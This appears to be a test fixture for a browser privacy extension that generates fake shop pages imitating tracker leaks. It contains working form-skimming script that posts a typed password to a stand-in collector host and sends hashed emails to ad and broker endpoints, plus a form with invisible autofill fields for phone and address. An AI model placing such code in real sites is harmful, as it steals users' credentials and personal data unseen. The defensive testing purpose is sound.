/**
 * The made-up sign-up page the end-to-end test and the store screenshots use: a newsletter form on
 * "shop.example" whose own script does what the Leaky Forms study saw real sites do. As you type,
 * it sends your email's SHA-256 to a data broker with `fetch` and to an ad network with a beacon;
 * when you leave the field, another to an ad pixel by image address (written as HTML, so only
 * Chrome's network rules can see it); your password to an unlisted collector, and a session
 * recorder's upload. After Submit it
 * sends the email to the data broker again. No real company's page or code is used.
 */

/** The page's address. */
export const DEMO_ADDRESS = "https://shop.example/newsletter";

/** The addresses the page's trackers send to, which the test serves and records. */
export const TRACKER_ADDRESSES = {
  dataBroker: "https://idsync.rlcdn.com/sync",
  adPixel: "https://www.facebook.com/tr",
  secondAds: "https://analytics.tiktok.com/api/v2/pixel",
  recorder: "https://in.hotjar.com/api/v2/client/sites/1/recordings",
  unlisted: "https://collector.unlisted-example.net/c",
  ownSite: "https://shop.example/api/check",
} as const;

/** The page's HTML; `trackers` changes where some of its sends go. */
export function demoPage(
  trackers: Partial<Record<keyof typeof TRACKER_ADDRESSES, string>> = {},
): string {
  return `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Lantern &amp; Loom newsletter</title>
<style>
  body { font: 16px/1.5 system-ui, sans-serif; margin: 0; background: #faf7f2; color: #222; }
  .top { padding: 18px 40px; background: #2e3a35; color: #fff; font-weight: 700; letter-spacing: .04em; }
  main { max-width: 440px; margin: 56px auto; padding: 32px; background: #fff; border-radius: 14px; box-shadow: 0 4px 24px rgba(0,0,0,.08); }
  h1 { margin: 0 0 8px; font-size: 26px; } p { color: #555; margin: 0 0 20px; }
  label { display: block; font-weight: 600; margin: 14px 0 6px; }
  input { width: 100%; box-sizing: border-box; padding: 11px 12px; font: inherit; border: 1px solid #ccc; border-radius: 8px; }
  button { margin-top: 20px; width: 100%; padding: 12px; font: inherit; font-weight: 700; color: #fff; background: #c0623a; border: 0; border-radius: 8px; }
</style></head><body>
<div class="top">LANTERN &amp; LOOM</div>
<main>
  <h1>10% off your first order</h1>
  <p>Join the newsletter for new arrivals and the occasional sale.</p>
  <form id="signup" action="/thanks" method="post" onsubmit="event.preventDefault(); window.subscribed();">
    <label for="email">Email address</label>
    <input id="email" name="email" type="email" autocomplete="email" placeholder="you@example.com">
    <label for="password">Create a password</label>
    <input id="password" name="password" type="password" autocomplete="new-password">
    <button type="submit">Submit</button>
  </form>
  <div id="pixels" hidden></div>
</main>
<script>
  const t = ${JSON.stringify({ ...TRACKER_ADDRESSES, ...trackers })};
  async function sha256(text) {
    const bytes = new TextEncoder().encode(text.trim().toLowerCase());
    const digest = await crypto.subtle.digest("SHA-256", bytes);
    return [...new Uint8Array(digest)].map((b) => b.toString(16).padStart(2, "0")).join("");
  }
  window.sent = { fetch: [], beacon: [] };
  document.getElementById("email").addEventListener("input", async (event) => {
    const email = event.target.value;
    if (!email.includes("@")) return;
    fetch(t.ownSite + "?email=" + encodeURIComponent(email)).then(() => window.sent.fetch.push("ownSite"), () => {});
    const recorder = new XMLHttpRequest();
    recorder.open("POST", t.recorder);
    recorder.send("compressed-recording-" + Math.random());
    // Ad tags hash an address once it looks whole; half of one identifies no one.
    if (!/^[^@ ]+@[^@ ]+[.][a-z]{2,}$/i.test(email)) return;
    const hashed = await sha256(email);
    fetch(t.dataBroker, { method: "POST", body: JSON.stringify({ email: hashed }) })
      .then(() => window.sent.fetch.push("dataBroker"), () => window.sent.fetch.push("dataBroker:failed"));
    window.sent.beacon.push(navigator.sendBeacon(t.secondAds + "?email=" + hashed));
  });
  // Like an ad pixel's automatic matching: when the field is left, its hashed value goes out as
  // an image address, written as HTML.
  document.getElementById("email").addEventListener("change", async (event) => {
    const hashed = await sha256(event.target.value);
    document.getElementById("pixels").innerHTML = '<img alt="" src="' + t.adPixel + '?ev=Lead&ud[em]=' + hashed + '">';
  });
  document.getElementById("password").addEventListener("input", (event) => {
    if (event.target.value.length >= 6) {
      fetch(t.unlisted, { method: "POST", body: "p=" + encodeURIComponent(event.target.value) }).catch(() => {});
    }
  });
  window.subscribed = () => {
    const email = document.getElementById("email").value;
    fetch(t.dataBroker + "?after=submit", { method: "POST", body: JSON.stringify({ email }) }).catch(() => {});
  };
</script></body></html>`;
}

/** The made-up shop's prize draw, whose form hides fields for autofill to fill in. */
export const HIDING_ADDRESS = "https://shop.example/prize-draw";

/** The prize draw: the demo page's looks, a name and an email to see, a phone and address hidden. */
export function hidingPage(): string {
  const hidden = `<div style="opacity:0;height:1px"><input name="phone" autocomplete="tel">
    <input name="address" autocomplete="street-address"></div>`;
  return demoPage()
    .replace(/<script>[\s\S]*<\/script>/, "")
    .replace("10% off your first order", "Win a year of yarn")
    .replace(
      /<label for="email">[\s\S]*autocomplete="new-password">/,
      `<label for="name">Name</label><input id="name" name="name" autocomplete="name">
       <label for="email">Email address</label>
       <input id="email" name="email" type="email" autocomplete="email">${hidden}`,
    );
}

/** The made-up shop's account page, where the person is signed in and types nothing. */
export const ACCOUNT_ADDRESS = "https://shop.example/account";

/** Where the account page sends the signed-in email, as hex SHA-256 or plain, by name. */
export const ACCOUNT_SENDS = {
  adPixel: "https://www.facebook.com/tr?id=1&ev=PageView&ud%5Bem%5D=",
  signIn: "https://accounts.google.com/gsi/status?login_hint=",
  ownSite: "https://shop.example/api/profile?em=",
  unlisted: "https://cdn.unlisted-example.net/p?em=",
} as const;

/**
 * The account page: on load, it sends the signed-in email's SHA-256 to an ad pixel and to an
 * unlisted site by image address, and the plain email to Google's sign-in service and to its own
 * site, the way a signed-in page does. Nothing is typed.
 */
export function accountPage(email: string, emailSha256: string): string {
  const pixel = (address: string) => `<img alt="" width="1" height="1" src="${address}">`;
  return `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Your account</title></head>
<body><h1>Your account</h1><p>Signed in.</p>
${pixel(ACCOUNT_SENDS.adPixel + emailSha256)}
${pixel(ACCOUNT_SENDS.signIn + encodeURIComponent(email))}
${pixel(ACCOUNT_SENDS.ownSite + encodeURIComponent(email))}
${pixel(ACCOUNT_SENDS.unlisted + emailSha256)}
</body></html>`;
}
